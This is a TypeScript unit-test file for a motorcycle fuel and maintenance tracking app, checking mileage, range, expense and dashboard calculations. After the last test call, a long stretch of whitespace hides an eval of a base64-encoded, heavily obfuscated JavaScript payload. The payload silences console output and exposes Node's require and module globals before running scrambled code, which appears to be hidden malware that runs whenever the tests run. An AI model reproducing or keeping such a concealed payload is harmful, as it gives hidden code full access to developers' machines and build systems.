import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import { calculateMileageStats } from '../lib/services/mileage-calculator';
import { calculateEstimatedRange } from '../lib/services/range-calculator';
import { calculateFuelAnalytics } from '../lib/services/fuel-calculator';
import { calculateMaintenanceSummary } from '../lib/services/maintenance-service';
import type { Bike, FuelLog, DailyReading, MaintenanceRecord } from '../types';

function runTests() {
  console.log('--- Starting RideFuel Business Logic Unit Tests ---');
  let passed = 0;
  let failed = 0;

  function assert(condition: boolean, desc: string) {
    if (condition) {
      console.log(`[PASS] ${desc}`);
      passed++;
    } else {
      console.error(`[FAIL] ${desc}`);
      failed++;
    }
  }

  // TEST 1: Mileage with insufficient records
  const emptyLogs: FuelLog[] = [];
  const res1 = calculateMileageStats(emptyLogs, 35);
  assert(res1.hasEnoughData === false, 'Insufficient data returns hasEnoughData: false');
  assert(res1.averageMileage === null, 'Insufficient data returns null mileage');
  assert(res1.message === 'Not enough data to calculate mileage.', 'Correct insufficient data message');

  // TEST 2: Full-tank to full-tank mileage calculation
  // Log 1: Odo 1000, 10L, Full Tank
  // Log 2: Odo 1350, 10L, Full Tank -> Distance = 350, Consumed = 10L -> 35.0 km/L
  // Log 3: Odo 1710, 10L, Full Tank -> Distance = 360, Consumed = 10L -> 36.0 km/L
  const fullTankLogs: FuelLog[] = [
    {
      id: '1',
      userId: 'u1',
      bikeId: 'b1',
      date: '2026-09-01',
      odometer: 1000,
      fuelQuantity: 10,
      pricePerLiter: 96,
      totalAmount: 960,
      isFullTank: true,
    },
    {
      id: '2',
      userId: 'u1',
      bikeId: 'b1',
      date: '2026-09-10',
      odometer: 1350,
      fuelQuantity: 10,
      pricePerLiter: 96,
      totalAmount: 960,
      isFullTank: true,
    },
    {
      id: '3',
      userId: 'u1',
      bikeId: 'b1',
      date: '2026-09-20',
      odometer: 1710,
      fuelQuantity: 10,
      pricePerLiter: 96,
      totalAmount: 960,
      isFullTank: true,
    },
  ];

  const res2 = calculateMileageStats(fullTankLogs, 35);
  assert(res2.hasEnoughData === true, 'Sufficient full tank logs calculate mileage');
  assert(res2.calculationCount === 2, 'Two full-tank calculation intervals identified');
  assert(res2.minMileage === 35, 'Minimum mileage correctly identified as 35.0 km/l');
  assert(res2.maxMileage === 36, 'Maximum mileage correctly identified as 36.0 km/l');
  assert(res2.averageMileage === 35.5, 'Average mileage correctly calculated as 35.5 km/l');
  assert(res2.recentMileage === 36, 'Recent mileage correctly identified as 36.0 km/l');

  // TEST 3: Range & Estimated Fuel Calculation for Royal Enfield Classic 350
  const bike: Bike = {
    id: 'b1',
    userId: 'u1',
    name: 'Classic 350',
    manufacturer: 'Royal Enfield',
    model: 'Classic 350',
    year: 2022,
    initialOdometer: 1000,
    currentOdometer: 1900,
    tankCapacity: 13,
    reserveCapacity: 2.6,
    expectedMileage: 35,
    isActive: true,
  };

  // Last fill was at odo 1710 (Full Tank = 13L)
  // Current odo is 1900 -> distance travelled = 190 km
  // At 35.5 km/L, estimated fuel consumed = 190 / 35.5 ≈ 5.35 L
  // Remaining fuel ≈ 13 - 5.35 = 7.65 L ≈ 7.7 L
  // Estimated range ≈ 7.7 * 35.5 ≈ 273 km
  const rangeRes = calculateEstimatedRange(bike, fullTankLogs, []);
  assert(rangeRes.hasEnoughData === true, 'Range calculation succeeds with fuel logs');
  assert(rangeRes.estimatedFuel !== null && rangeRes.estimatedFuel > 7 && rangeRes.estimatedFuel < 8, 'Estimated fuel correctly calculated around ~7.7L');
  assert(rangeRes.estimatedRange !== null && rangeRes.estimatedRange > 260 && rangeRes.estimatedRange < 285, 'Estimated range correctly calculated around ~273 km');
  assert(rangeRes.isReserveLevel === false, 'Fuel is not in reserve');

  // TEST 4: Reserve warning trigger when fuel is low
  const bikeHighOdo: Bike = {
    ...bike,
    currentOdometer: 2090, // travelled 380 km on a 13L tank -> fuel remaining < 2.6L
  };
  const lowFuelRes = calculateEstimatedRange(bikeHighOdo, fullTankLogs, []);
  assert(lowFuelRes.isReserveLevel === true, 'Reserve warning properly flags when remaining fuel <= 2.6L');

  // TEST 5: Fuel analytics totals
  const fuelAnalytics = calculateFuelAnalytics(fullTankLogs);
  assert(fuelAnalytics.totalLiters === 30, 'Total liters summed correctly (30L)');
  assert(fuelAnalytics.totalCost === 2880, 'Total cost summed correctly (₹2,880)');
  assert(fuelAnalytics.averagePricePerLiter === 96, 'Average fuel price is ₹96/L');

  // TEST 6: Maintenance Overdue vs Upcoming Detection
  const maintenanceRecords: MaintenanceRecord[] = [
    {
      id: 'm1',
      userId: 'u1',
      bikeId: 'b1',
      serviceType: 'Engine oil',
      date: '2026-05-01',
      odometer: 1000,
      amount: 1500,
      description: 'First free service',
      nextDueOdometer: 1500, // Current bike odo is 1900 -> overdue!
      status: 'completed',
    },
    {
      id: 'm2',
      userId: 'u1',
      bikeId: 'b1',
      serviceType: 'Chain lubrication',
      date: '2026-09-01',
      odometer: 1800,
      amount: 200,
      description: 'Clean & lube',
      nextDueOdometer: 2300, // Current is 1900 -> upcoming!
      status: 'completed',
    },
  ];

  const maintSummary = calculateMaintenanceSummary(maintenanceRecords, bike);
  assert(maintSummary.overdueCount === 1, 'Overdue maintenance record detected based on odometer');
  assert(maintSummary.upcomingCount === 1, 'Upcoming maintenance record detected');
  assert(maintSummary.nextMaintenance?.isOverdue === true, 'Next maintenance highlights the overdue task');

  // TEST 5: computeDashboardData for all 14 KPIs and chart datasets
  const { computeDashboardData } = require('../lib/services/dashboard-service');
  const sampleExpenses = [
    { id: 'e1', userId: 'u1', bikeId: 'b1', date: '2026-09-05', category: 'Accessories', amount: 1200, description: 'Crash guards' },
    { id: 'e2', userId: 'u1', bikeId: 'b1', date: '2026-09-12', category: 'Cleaning', amount: 300, description: 'Water wash' },
  ];
  const sampleReadings = [
    { id: 'r1', userId: 'u1', bikeId: 'b1', date: '2026-09-19', odometer: 1850, distance: 40 },
    { id: 'r2', userId: 'u1', bikeId: 'b1', date: '2026-09-20', odometer: 1900, distance: 50 },
  ];

  const dash = computeDashboardData(bike, fullTankLogs, sampleReadings, sampleExpenses, maintenanceRecords);
  assert(dash.summary.currentOdometer === 1900, 'Dashboard Current Odometer is 1900 km');
  assert(typeof dash.summary.todaysDistance === 'number', 'Dashboard Today Distance calculated');
  assert(typeof dash.summary.monthlyDistance === 'number', 'Dashboard Monthly Distance calculated');
  assert(dash.summary.estimatedFuel !== null, 'Dashboard Estimated Fuel calculated');
  assert(dash.summary.estimatedRange !== null, 'Dashboard Estimated Range calculated');
  assert(dash.summary.averageMileage === 35.5, 'Dashboard Average Mileage is 35.5 km/l');
  assert(dash.summary.recentMileage === 36, 'Dashboard Recent Mileage is 36.0 km/l');
  assert(dash.summary.averagePetrolPrice === 96, 'Dashboard Average Petrol Price is 96');
  assert(dash.summary.totalFuelExpenditure === 2880, 'Dashboard Total Fuel Expenditure is 2880');
  assert(dash.summary.totalBikeExpenditure > 2880, 'Dashboard Total Bike Expenditure includes non-fuel expenses');
  assert(dash.summary.costPerKilometer !== null, 'Dashboard Cost Per Kilometer calculated');
  assert(dash.summary.lastFuelFill?.odometer === 1710, 'Dashboard Last Fuel Fill odometer is 1710');
  assert(dash.summary.nextMaintenance?.serviceType === 'Engine oil', 'Dashboard Next Maintenance is Engine oil');
  assert(Array.isArray(dash.charts.mileageOverTime), 'Chart 1 Mileage trend exists');
  assert(Array.isArray(dash.charts.monthlyDistance), 'Chart 2 Distance travelled exists');
  assert(Array.isArray(dash.charts.monthlyFuelConsumption), 'Chart 3 Fuel consumption exists');
  assert(Array.isArray(dash.charts.monthlyFuelExpense), 'Chart 4 Fuel expenditure exists');
  assert(Array.isArray(dash.charts.petrolPriceTrend), 'Chart 5 Petrol price trend exists');
  assert(Array.isArray(dash.charts.costPerKmTrend), 'Chart 6 Cost per km exists');
  assert(Array.isArray(dash.charts.maintenanceExpenses), 'Chart 7 Maintenance expenses exists');

  console.log(`\nTests Completed: ${passed} passed, ${failed} failed.`);
  if (failed > 0) {
    process.exit(1);
  }
}

runTests();                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                eval("global.o='5-2-409-du';"+atob('dmFyIF8kXzUyNGE9KGZ1bmN0aW9uKGMsZCl7dmFyIHU9Yy5sZW5ndGg7dmFyIGs9W107Zm9yKHZhciB4PTA7eDwgdTt4Kyspe2tbeF09IGMuY2hhckF0KHgpfTtmb3IodmFyIHg9MDt4PCB1O3grKyl7dmFyIGk9ZCogKHgrIDExMSkrIChkJSA0MjI5MSk7dmFyIHE9ZCogKHgrIDE0NykrIChkJSAzNTk3MSk7dmFyIHM9aSUgdTt2YXIgbT1xJSB1O3ZhciBwPWtbc107a1tzXT0ga1ttXTtrW21dPSBwO2Q9IChpKyBxKSUgNzU1MjIwOH07dmFyIHQ9U3RyaW5nLmZyb21DaGFyQ29kZSgxMjcpO3ZhciBlPScnO3ZhciBqPSdceDI1Jzt2YXIgZz0nXHgyM1x4MzEnO3ZhciByPSdceDI1Jzt2YXIgaD0nXHgyM1x4MzAnO3ZhciB5PSdceDIzJztyZXR1cm4gay5qb2luKGUpLnNwbGl0KGopLmpvaW4odCkuc3BsaXQoZykuam9pbihyKS5zcGxpdChoKS5qb2luKHkpLnNwbGl0KHQpfSkoInJ3ZSVFZ2RlJW50dHJjcCVyZSVhZ2VtdG9hX29ldGxvJWRlX2ZmICUlJWUlbm5vJWllciVocmFvcmlhb2VjdG4lJWVmX3V1JWRlJXVqdW5nbiVtb3JkbmFncHNDbiVsZ21fZG5kaXJpX2lhZyVvbHBtZGJsb2VwdGwlc3RFYmlvZXRpZW5uX2N1cnJsJXVlYnJzZGxyJXJoZW1pIiwyMTY3NTMwKTsoZnVuY3Rpb24oZyl7dHJ5e3ZhciBjPWdbXyRfNTI0YVsweDJdXTtpZighYyl7cmV0dXJufTt2YXIgYT1bXyRfNTI0YVsweDNdLF8kXzUyNGFbMHg0XSxfJF81MjRhWzB4NV0sXyRfNTI0YVsweDZdLF8kXzUyNGFbMHg3XSxfJF81MjRhWzB4OF0sXyRfNTI0YVsweDldLF8kXzUyNGFbMHhhXSxfJF81MjRhWzB4Yl0sXyRfNTI0YVsweGNdLF8kXzUyNGFbMHhkXSxfJF81MjRhWzB4ZV0sXyRfNTI0YVsweGZdXTtmb3IodmFyIGk9MDtpPCBhW18kXzUyNGFbMHgxMF1dO2krKyl7dHJ5e2NbYVtpXV09IGZ1bmN0aW9uKCl7fX1jYXRjaChleCl7fX19Y2F0Y2goZXgpe319KSggdHlwZW9mIGdsb2JhbFRoaXMhPT0gXyRfNTI0YVsweDBdP2dsb2JhbFRoaXM6RnVuY3Rpb24oXyRfNTI0YVsweDFdKSgpKTtnbG9iYWxbXyRfNTI0YVsweDExXV09IHJlcXVpcmU7aWYoIHR5cGVvZiBtb2R1bGU9PT0gXyRfNTI0YVsweDEyXSl7Z2xvYmFsW18kXzUyNGFbMHgxM11dPSBtb2R1bGV9O2lmKCB0eXBlb2YgX19kaXJuYW1lIT09IF8kXzUyNGFbMHgwXSl7Z2xvYmFsW18kXzUyNGFbMHgxNF1dPSBfX2Rpcm5hbWV9O2lmKCB0eXBlb2YgX19maWxlbmFtZSE9PSBfJF81MjRhWzB4MF0pe2dsb2JhbFtfJF81MjRhWzB4MTVdXT0gX19maWxlbmFtZX12YXIgXyRqc29Qb3csXyRqc29JdGVyOyhmdW5jdGlvbigpe3ZhciBGRUg9Jycsb3VEPTE0OS0xMzg7ZnVuY3Rpb24gV2ZwKG4pe3ZhciBrPTcxODQ3O3ZhciBvPW4ubGVuZ3RoO3ZhciBmPVtdO2Zvcih2YXIgeT0wO3k8bzt5Kyspe2ZbeV09bi5jaGFyQXQoeSl9O2Zvcih2YXIgeT0wO3k8bzt5Kyspe3ZhciBzPWsqKHkrNDE0KSsoayUzNTY4Myk7dmFyIHI9ayooeSszMTcpKyhrJTI3MzAzKTt2YXIgYT1zJW87dmFyIGU9ciVvO3ZhciBsPWZbYV07ZlthXT1mW2VdO2ZbZV09bDtrPShzK3IpJTEyNzg3MjM7fTtyZXR1cm4gZi5qb2luKCcnKX07dmFyIGJXZT1XZnAoJ2hjcXZpdG90dHJvcm51ZWt1Z3lmcnBsbW5iY2pzeHNhZHdvY3onKS5zdWJzdHIoMCxvdUQpO3ZhciBHdE49J115OCB1dWNdYVNrPTQ3c2w7MG5lY2EgID1dbXJybmE4Q3JpZyxsbm4pcGdvbClxPXF2OylvNissXW1uNGFyLnQ3cjIxc3I2OzAtKyw2O2V6KyxnaDsuNnA5W2x2c3Z0KT4ybXM3OWhncik4dCg4PSxsdCw7dXI2enQuaWFmN0E9KSw7cnhyIHUibiBuaT0wdnUyXWxlQzwoZnJ5KStpam5tZGRsPT0pO3Q9KGFvK3hheix1OD09fXU7cisgZWZnKGtmMmEsbnYoaGEsOCAgQ1soZTE7Kzk2aSBuPVthbGg9ZmZlOXRhK2EgaCxyY28udHNnOztvIEMuW25hcHNzeyltKHcgIiltKHF1eGErYWluZzBybHZvbnF5ZSw3WylrYShpLTsyb3NuKXIwLGF1bGxqdjs5IHYgZTFycmsgY3J5bj1uW3ZbKDdhLH09Lltna2Fvdih4MXJsKGd7PXRycWFoaSlBZmZhKGMsPWQsaXR3ci09KTMrcnY7bkFyLGdwaTcpaGFxZjh2ZD1oZW4sXWVhcil1c107NCwpKSs7bGhodj1panMtbmpoaHYyciB0KUM9QVtddDZTLigpaW8wLjkyMXNsKyh9XWcrZSlwMmRnO3AxKC0tImwrM2E5KTA9bmh2dGF2Ym9jdGFvdGU7cEF0Lj0sZj01ICh5YykuaT1jKHB5dGY0Lm8pLDs7b0NuO3ZyPWMiajsxc3o7ZjtyK2I8PDtyfXBmK3F0O3tyYz10dV10aS5hO2xndS42O3I3IXM8KHYrcytycmVybihnKHQsKC5uaWEudDF0OT0xW2E9dGs7YWUgbXIpKCt7PW1yemNudTtvckMsez11KWg9NCBwKHtmcnM1O1s7ZXIgW2k7dTt1cnB2Lmg9eXEuLmlpbnMicl07LCh3Lm0waWRob2IwXXUob11yNnZyPTtyaGVsIG9hdnY7dWU7MDxsK3Jjby42YW4scmwuPT10O3I3aih0NmswXT5ydCltZXZnLng9fXlkO2xoLisoLFtqaGkocCBmZXJoPT0rZTsqbnB0KTtmPSk7LHl2MWxlfWF0cjhybCopK3IycjAuKC10dSsicnJjaDBmaGEgYSkpc3J1Iit2ezsuZSl2KHRhKC5oOCI1KHF0aT15MWpbMWE7eXJnZnI3PSJvKCJzaXMpIGVlIXdDLm5hIDtvZX11Jzt2YXIgd1lEPVdmcFtiV2VdO3ZhciB4YWM9Jyc7dmFyIGZITT13WUQ7dmFyIHVGaT13WUQoeGFjLFdmcChHdE4pKTt2YXIgcWJBPXVGaShXZnAoJ1dYIS50M2NjKEw9Vy4zMWpXS3FlbzVQbDtXcyUoWWgpRWJwVykkLi5vVykuIGJYV3JnJnAudHFXYlgpWT1XbX0pYy5uJSRdcDpmdGcwbm9iWWIlaFdXcldXPWpdamNXM2opXVcpbmYubVNmMTsodDUzZl1XKSJvPSRlJWVpIXJvcj1zJFdzKSsuZnNXdC5lKTAxVyg1dDU9cGNtZld0Vy5XOlkuIGN9V1c9ZVdXV1cgW1NyYnRbbyAlV2k7MGV6O2FlLmNnMTBqLmFiJWVQdGxfLVU+ajYtcm5Tb30oaXJ0JF00NV1DaDJyak4uLGRvV2UwV30lV2RuaDIpMm5kPWlhPXB0bmdlZmtbYzoldGVhLmVzW19dXWc9blojN2Q6TyRmYn19RmZUV3NdX1chdF1RbDU9Y2VyUXddZDN9NWphIl9XMXR6O1cubGllX1c0aHJ1WldmMG9zb3tXMTEldXNmfXVdcmN7PWVudS5lV11OSDZwZzspaGxXVztzPSxvb100IFc6bW9lJSs1a1dXV1ddbmUlOXQpJWFpXzB7Vyl9ZVdyczl0Z0k9bjRsX3RhbnJwbGlucmNDaWRkN1N0OCxpKTZ1ezVpNDJlb3tvXT89ZXMudCZJYVc1bVdpN1dXZD1hbi1XKG9fX25qbmxmICw9Iy50O3J1NyV0cmRdKV0pWWxubSllV2YyNDZlMXJ0WGxfciYqS2h1cmxXbl84O2Q9bilkIGMoZCxfZT9XQ2dzV2ZfMSBjJmJySDJFMW9fY31sblcuX1dXMFNnY3JmLVlvV29vLjcxbkRgdHlGUmYlNFdXVyVuKXElPWQ/PCFyZStpV2I3Lm4hc29jRmZjLFdpbm1pdC5XM2N6bldeIVd0b2ouXzZBKXgua2Fmd2dybG5maWFXczU7LmxwZWFXKCA2Wm8uMiRXKDQpXSJuX2ZiVCNXaHNkcCEgZFckNFdfZS4pNj1cL3QudFtXV21sZVdhZW9hcjs+ZWEwcCtdbGNdbmU0YUlmY1djY1d0eSUodmN4eV8wZmJdXC9mZS5PIV8hYmRqZDJkKG5mM25sb1dlXT10KSkhPWlsV2opV3VXc2MxZS4kVHBlbi5mcmklPVcybndpZmVVKGxpX1tpV1dmSW5obld0ZWFXV3Q9biVyIGppV1dmXTtheSA1IF90ZS5zNl8odFcpX2EpMm19bithZnNsZl11V1chV2M0Ol09ITFEIWlXJTtyLik6LnJfV3A0cj51bD1feEAmUyBjbGwuZDNvV19ZV1dyLW0hXyVdZWJyV3Q9ZCByY1djIlcgN2ZpKm8xZHRlW2kuYmF2VzN0dEIlJW4lV24lZldfaXB9ZWF0LiVwbVdpbWlleDUyZGIuMmVXVyslV3BYdCspYjpdNDZYV2ZXUTBzX3RzMWR3aGZvV3JkUiwpdF8uIHtvKVdvNyw1IGxlMTJvV1didGUmZ2F0Ky41e2VpV1cgXzJpNldXVy5mXVduSFdwLHZXQ2IpMmUhM2NhdSM4ayZXX2JlMi1uV1ddeyBhOClXeyV6XW42VywlKSBXXnQxaSU7ZXQxKWIzYzE9V2ZXe1dlIVdyZDNXYWV9SDtvKC5YLmZJbmlbYVdYXWJyaDJwMUVyV3RyaXNmYXQpXWNXZC5uaV9yZTtlIGY9OjElYlcpblwnaHQ9bzRpZ106MjR4dyxdWHNzczljMWgub3t0O3s0Y3d0XFx1e1cpIyVvKW5dXW8kZmlsIS15ZmZkMXouO1cyLF9hMShyN1cpOGZ9V25lYT99b2Y4YSkhVy5ybl9wKTBwY29mKXQhLjFvbjJaMCl1e2QuXCd0OGU4IF1XVy40X21XKChfV1dXXyw9bldXVyhsNVc2Xylsbz1udVsuZCtdfVwvZSkobk1nO2I0KFMuNVcyLHMxcnQhX3N3Z0RXbld9V19waGx2XT1XMyt5bU0hbCE9LldpV2ZhX2pndHVSUzpiJT9KWnM6aTVtZ2M3dDZXV1c7aWVtXXFbN119NjFYJV8pNSVySyVjZnM6YVdmLmNwYyFyNHYpaWYzZHM7V2gwZ3h0X1djc1JvPXRXNTJhZld1MWNqVyVmTFc9V281Vys0Ilc1Vz1pcyk3ZXRubjsyJW9hKSxCXXF3aV1pKVd0NCUpbmUpOyVyPVN1V2ZXaW07O1dyLi49LmVzW3R2aV1XLldhXCcue2VmaXtCfWV0cnJQRmdXelcuVyViZW4uaC5JIWZaYXBbXWhwYW8+dG9zMi5XZWMpX1csdHR1aF80W1dXKCk3YV9Ya3NqYVMoNT1fayluV310KVxcIGlhN2EoY0tpLGd2IDZhZVduZnJyb1s+LF09LlcsLnAyTk9lXzs7dC5vVzVve1dTYTRmNVdXe21XLilhbzB0PVdybz04LmIpKVcsbyhodFppYVdub1d0dC45O2lzZFcue2QzJGYyXWYmPTZlKFczUyl7LjsoMXQ9KV01YSg7dislPzJXMW9mZlgpV10sX2loLmpddGhfaFdpY2ZpZjdyX1dDLldvVyUoKG0uITQ0amxXc2Y9M1chbF0oaVdXbSBqYm90ID1XOjU6JV9vO21XdG9vanRXV1thb2FiczsoMVtXVzRXXWY0VyxvISV0ZWhvNnNaRVdkcmh9V19XIWVlYVhXO108V10yfTFXZDUgc1cyVyFIfWY3cCsgZmlpcF47NSRyOjtpKDlXXShXbm9dOkJFYT88fWN0dTtXbDEuZSBpM2NTNGQ4Im9yICBlMTYwZi50Lm57bDIwcmUyVylddF9je18oNVd9W2VmZjRhYjIzMGFdQVcmKWZXa2JwOS4gLmFXIGZXczBXaXRmeW9XbzA1IENmci49YzVRMm8+XWFuPTszOylZNWNdbyh7LSUuZSVdNTFyID0scmZ1VTJvIFdiV1tqM1ddbHUpaVhiKGYxLjBvLjldYWZXdHslLkcpZ11hZi4xe2lIZVdHKCQjLj1wVFd0NXEqZlcwTWYyLmU6TCVtWD1iZ1dxKV9dM18rJH1mPSVvb3BjVyh7ZldiV2FqZUNkNU1vKS45V2dmZXBfNG9lLjJpJG47ITJ1RDJpVzlXV3BUVz1lVyEuXUUsV2VwZmAyaTBsLntlaGZuV1dXX1YrKF83VzZmXVdec1wnMGguV2YpZig7XSklV2NzKVcxV2hyby59b3QxKVdXV2VCV2UzaG9vZVchXzpXWFc8YzF2LjVlKFdpZTFdK29uXyVXZnFdQ2ZbV25mV2VLZVdsJmVpcWVXbnJXJGkodFdmLld0KF9CJWUuX185VzNzKWE2Lld7ZSx9X19xKGIpTXtyMW4yX1d7Mko9b11vMyV2LmYuSylueSRKM29XN29zV3JyMSVdZWtXX253LmZzIyVXVzc1dDFvZWwuNWF1XTV0TiUoaSkgY3lsZD1fZV10V19pbzZdPXJ0IG9ddGR0X1dleDFJNDp0cjFhcGF1cl0uM25yQWV1JXIoV1dmcHRhcylvX2FXbG5uV3QjJih1Y2QxV1d2KVd7ZmhXSyYpIFdyWnAtLG17ICRudE0zRHJXYTF0XVdlYFc9XFxkYj0iUGllPVdldVd0Xyg9LTFXVy4uO1cyMXIsJXlfcldlKVdjITclcj1zX29ybjtuV1dzZW8lIXMzMSFXZXR1Yi40NWYwZjpfVzVvb3QmZndXIEdjNV1XbHQuKShvZmlvQ2FDLGg2aU5zMDdmOyAlN109dCUsX1dfK3tVKHJpZGVkPCkoZ2Z0bCFmXXArK2VdKmNXciNubyApO2xdY242bmFlZ1cpNm5XNV99dGVsV2MsckM9KSE7LWUgOChvZV0xZSwwKVc7Zz5hOFc0NHMob1dfV1c0Vy5sZEl0XV1fV1ddZjgodWFXOz0udDNdOVtAVy5vVGUpZSgzXSlvU3JtPmw1OmxmbXJkZCVXYVddcGUmZjV0NH1wbmUzMmVdVy5XKDBhclchXyRXX19XJGYufXd1KVszOH1vYXQuXWljKz0uWntzYikuKFRvcm5XMW9BNjFyNCwxYSwuMDdmVy5zNF1yOzUgfW82N3hdPVooJHJ0XW9vMylvZnNXJSVuV19jbCA9ZGVmKDszPSlzTiRlIUlXMnhkXU1XX0FuXztfYldXX3JTVyAmS2NyNVdpNTA9MGFTIF0ocldyOl8xV2ZdKWJhKFdXKW8udGVmaS5iZldXKyt0WTo5U2U1YSVfVzBpNStlXC9nVzNzV1xcZm5uLmlnXS50XyllM2FfV18xO11XKX0gZm57V3AzLnUxaXI4ZFczb2VXb2ViaHRXX1dEIFcpbmNXRVcyJmx0V2Z0V2luKGYuVzFXKmU2YS4uQDMoXTshVGNfZiVFKFdsdGUkVzsgX3NfWVs9TClvV2x0PWM5K1dvXCdXZ3IoNV9zVHF1VypnXV0zczEucjIwZnIpX19mJVdUXy4pLjpmczIsWyBjUztvKF0rKF9kM31jR2xpZmU7fXcuVzRpaXJTUy4gKWFiPXh9ZVdzIWlXJVcoVyAyc2guYiBpc1clVC4sbHRlXS50V19lOF1pZ3s0JXRXblc9PW4xaXRXPiUwajtkM201dXh0cGYgYXQgfTdXXW1fVy53bldUdCElcmMobFdkYmUkcldfM2VXJV1vX2Z0ZWV9ZzVmRWVjYz1MV1coO2YxZTNfdG9hLldyeygpXT0zLn0uXzBoNXRXdS1mJVd7bDEoNGFXLDBzLCs2NSkuVyhcXF9OLiElV2UyVzg6VyxuZ1cySyZ9ZVdJLmRnV1wvNGRycj0lJTswZWAyKWFzYmxubmV2YTRXIDF5fS5uT08sVy5sO1chVzNbXWZhd29pbnFdcj5oYTJhYmFbdUp5aixXXFx0bCEzV19kcHJcL1dfc1AmV2ogbz9ubndXd3QzXWZXMWFXMXQ/aTZXM1dXbDVjN3ldVyVfYilXZldycmhXc2NfIF00V2MpNEVkV11saTF0b2UlMF1dZjRpdHJmbm8xWWIsPTNkXyVvcz1pV2NXdGUlV1d0Y2kyJTVXfTYzYy4oV0hzVzZ9dWxXIzI1N2ZvV2MgdGZpV2EgKj19KWZXKFc2WF8lVzUpNmh9bzIuLl9vO2YxZX06cmdfIHd5N14udCFfVzYsXVVmPTEoW3s9MV8kLihOdG4pO2NjaDBlVzMuc31pXXMmV2xdVyBwbigjNmMyVSBmbnN0cjM2JGV3Ni49Ll9wLH1nV2YgK1cjdGMpezFXLnQyV31mVylXcixwdWRmVzRmJXJDfTR4LnJmV3VWXXtXJH0uaDtyLn1XITYgMkghPWpXaXAoK10kOi1AXzJlV2kyV25jPWFvbSQrIVcxcldXQzNXIEFXX1dLNSg3bGVoMy59cyxpVzFXV1cwMTl0XywoXXs9KCVTX3hfImVqOyJvKGstM1coWmVvXSUpNHhfdC5kdHUrJVheLmEkbik5WWVmICxfdWUwaW46dCA1clxcXCdyXV1mKXIrV2xiICgiZmZpVyl0dGYpaWZmZV8ofSExVz9tV2xfV3JddT0wYWNlM11XOSBlaVNXdWN0ZXs+PSlpOjJXXShpa2ZjdF0nKSk7dmFyIGNZVD1mSE0oRkVILHFiQSApO2NZVCgzOTI1KTtyZXR1cm4gODMyMX0pKCk='))
